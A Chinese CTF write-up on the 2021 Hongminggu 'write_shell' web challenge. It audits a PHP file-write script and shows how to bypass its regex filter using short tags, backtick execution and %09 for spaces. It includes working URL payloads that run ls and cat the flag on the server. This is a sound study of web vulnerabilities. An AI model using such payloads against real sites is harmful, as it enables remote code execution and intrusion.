---
title: "[红明谷CTF 2021]write_shell"
category: "笔记"
date: "2024-05-30T03:52:00+08:00"
slug: "buu-hongminggu2021-write-shell"
excerpt: "考点：代码审计，rce，空格绕过，短标签。打开题目之后就是一段代码我们进行审计 可以看到是有两层绕过的一个check一个是waf，因为waf中有preg\\ match函数，我们通常的办法是直接…"
tags: ["CTF","BUUCTF","Web"]
image: "/assets/template/cover-library.jpg"
cardPosition: "50% 50%"
---

## 考点：代码审计，rce，空格绕过，短标签

打开题目之后就是一段代码我们进行审计

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
function check($input){
    if(preg_match("/'| |_|php|;|~|\\^|\\+|eval|{|}/i",$input)){
        // if(preg_match("/'| |_|=|php/",$input)){
        die('hacker!!!');
    }else{
        return $input;
    }
}

function waf($input){
  if(is_array($input)){
      foreach($input as $key=>$output){
          $input[$key] = waf($output);
      }
  }else{
      $input = check($input);
  }
}

$dir = 'sandbox/' . md5($_SERVER['REMOTE_ADDR']) . '/';
if(!file_exists($dir)){
    mkdir($dir);
}
switch($_GET["action"] ?? "") {
    case 'pwd':
        echo $dir;
        break;
    case 'upload':
        $data = $_GET["data"] ?? "";
        waf($data);
        file_put_contents("$dir" . "index.php", $data);
}
?>
```

可以看到是有两层绕过的一个check一个是waf，因为waf中有preg\_match函数，我们通常的办法是直接进行数组绕过，但是waf这加了一层数组判断，也就是说我们不能进行数组绕过，需要我们使用别的方法
可以看到主函数这里最终是

```
if(!file_exists($dir)){
    mkdir($dir);
}
switch($_GET["action"] ?? "") {
    case 'pwd':
        echo $dir;
        break;
    case 'upload':
        $data = $_GET["data"] ?? "";
        waf($data);
        file_put_contents("$dir" . "index.php", $data);
}
```

这里如果action传入pwd我们可以看到文件储存的路径，如果说action传入的是upload，那么将会在文件路径下写一个index.php文件，然后里面写入我们data传的内容
但是这里对data的内容进行了过滤preg\_match("/'| |\_|php|;|~|\\^|\\+|eval|{|}/i",$input)
1、过滤了php,我们不能用<?php 这里要使用短标签<?=
2、过滤了eval函数和\_也就是说shell\_exec函数也不可以使用，这里我的思路是反引号命令执行，因为反引号是无回显命令执行，所以我在构造的时候利用print将其进行输出
3、过滤了空格，有很多绕过空格的方法，这里我使用的是%09
构造payload

```
?action=upload&data=<?=print(`ls%09/`)?>
```

然后通过pwd获取的路径进行访问

![](/assets/legacy/c83d963a24ab.webp)

```
?action=upload&data=<?=print(`cat%09/flllllll1112222222lag`)?>
```

![](/assets/legacy/cbbe5c1c1635.webp)

得到flag
